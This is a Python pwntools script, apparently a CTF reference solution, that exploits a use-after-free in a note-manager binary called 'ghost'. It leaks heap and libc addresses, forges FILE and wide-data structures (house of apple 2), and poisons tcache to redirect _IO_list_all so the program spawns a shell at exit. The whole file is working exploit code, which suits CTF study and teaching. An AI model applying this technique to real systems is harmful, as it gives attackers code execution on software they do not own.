#!/usr/bin/env python3
"""ghost 参考解（PIE + Full RELRO，house of apple 2）

漏洞在"复制"：dup 直接浅拷贝 struct，两个槽位指向同一块 chunk；
删掉副本后原槽位还留着野指针，UAF 读写就是这么回来的。

利用链:
  1. dup 出别名 -> del 副本 -> show 别名读 tcache fd (safe-linking)
  2. 先占好三块堆, 后面用 edit 填伪造的 FILE / _IO_wide_data / 假 vtable
  3. 填满 tcache 再多 free 一个 -> unsorted bin -> libc
  4. tcache poisoning 把 _IO_list_all 改成假 FILE
  5. 退出 -> _IO_flush_all_lockp -> _IO_wfile_overflow -> system("  sh;")

本地:  cd source && python3 ../writeup/solve.py
远程:  python3 solve.py REMOTE <host> <port>
"""
import sys
import time

from pwn import *

context.arch = 'amd64'
context.log_level = 'debug' if args.DEBUG else 'info'

BIN = './ghost'
elf = ELF(BIN, checksec=False)
libc = ELF('./libc.so.6', checksec=False)

MAIN_ARENA_BINS = 0x21ACE0           # main_arena + 0x60
IO_LIST_ALL = libc.symbols['_IO_list_all']
IO_WFILE_JUMPS = libc.symbols['_IO_wfile_jumps']
SYSTEM = libc.symbols['system']


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()


def sync():
    io.recvuntil(b"> ")


def add(i, sz, data, title=b"note"):
    io.sendline(b"1")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    io.recvuntil("标题: ".encode())
    io.sendline(title)
    io.recvuntil("大小: ".encode())
    io.sendline(str(sz).encode())
    io.recvuntil("内容: ".encode())
    io.send(data)
    sync()


def dele(i):
    io.sendline(b"2")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    sync()


def show(i, n):
    io.sendline(b"3")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    io.recvuntil("长度: ".encode())
    io.recvline()
    data = io.recvn(n)
    io.recvline()
    sync()
    return data


def edit(i, data):
    io.sendline(b"4")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    time.sleep(0.05)
    io.send(data)
    sync()


def dup(src, dst):
    io.sendline(b"6")
    time.sleep(0.05)
    io.sendline(str(src).encode())
    io.recvuntil("目标槽位: ".encode())
    io.sendline(str(dst).encode())
    sync()


def quit_ghost():
    io.sendline(b"12")


io.recvuntil("LADD".encode())
sync()

# ------------------------------------------------------- heap：别名 + UAF
add(0, 0x20, b"A" * 0x20, b"a")
add(1, 0x20, b"B" * 0x20, b"b")

dup(0, 2)
dele(2)                            # 副本释放，槽位 0 还指着
dup(1, 3)
dele(3)

mangled = u64(show(0, 0x20)[:8])   # chunk0 >> 12
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30
log.success(f"chunk0 = {u0:#x}  chunk1 = {u1:#x}")

# --------------------------------------- 先占住伪造结构用的三块堆（地址固定）
fake_file = u0 + 0x60              # 0xF0 的 chunk
fake_wide = u0 + 0x150             # 0x100 的 chunk
fake_vt = u0 + 0x250               # 0x90 的 chunk
add(4, 0xE0, b"F" * 0xE0)
add(5, 0xF8, b"W" * 0xF8)
add(6, 0x80, b"V" * 0x80)

# ------------------------------------------------------------- libc leak
for i in range(7, 15):
    add(i, 0x100, b"C" * 0x100)
add(15, 0x100, b"guard")           # 防止和 top 合并

for i in range(7, 14):
    dup(i, 20)
    dele(20)                       # 前 7 个塞满 tcache

dup(14, 20)
dele(20)                           # 第 8 个进 unsorted bin

fd = u64(show(14, 0x100)[:8])
libc_base = fd - MAIN_ARENA_BINS
system = libc_base + SYSTEM
io_list_all = libc_base + IO_LIST_ALL
wfile_jumps = libc_base + IO_WFILE_JUMPS
log.success(f"libc_base = {libc_base:#x}  system = {system:#x}")

# --------------------------------------------------------- 伪造 FILE 结构
file_payload = bytearray(0xE0)
file_payload[0x00:0x08] = b"  sh;\x00\x00\x00"   # _flags 同时充当命令串
file_payload[0x20:0x28] = p64(0)                  # _IO_write_base
file_payload[0x28:0x30] = p64(1)                  # _IO_write_ptr
file_payload[0x68:0x70] = p64(0)                  # _chain
file_payload[0xA0:0xA8] = p64(fake_wide)          # _wide_data
file_payload[0xC0:0xC4] = p32(0)                  # _mode
file_payload[0xD8:0xE0] = p64(wfile_jumps)        # vtable

wide_payload = bytearray(0xF8)
wide_payload[0x18:0x20] = p64(0)                  # _IO_write_base
wide_payload[0x20:0x28] = p64(1)                  # _IO_write_ptr
wide_payload[0x30:0x38] = p64(0)                  # _IO_buf_base
wide_payload[0xE0:0xE8] = p64(fake_vt)            # _wide_vtable

vt_payload = bytearray(0x80)
vt_payload[0x68:0x70] = p64(system)               # __doallocate

edit(4, bytes(file_payload))
edit(5, bytes(wide_payload))
edit(6, bytes(vt_payload))
log.success(f"fake FILE @ {fake_file:#x}, wide @ {fake_wide:#x}, vt @ {fake_vt:#x}")

# ------------------------------------------- tcache poisoning -> _IO_list_all
edit(1, p64(io_list_all ^ (u1 >> 12)))
add(24, 0x20, b"X" * 0x20)                        # 先弹掉 chunk1
add(25, 0x20, p64(fake_file) + p64(0) * 3)        # 落到 _IO_list_all
log.success("_IO_list_all -> fake FILE")

# ------------------------------------------------------------------- 触发
quit_ghost()
time.sleep(0.3)

if args.INTERACTIVE:
    io.interactive()
else:
    io.sendline(b"cat /flag")
    time.sleep(0.5)
    print(io.recvrepeat(2).decode(errors="replace"), end="")
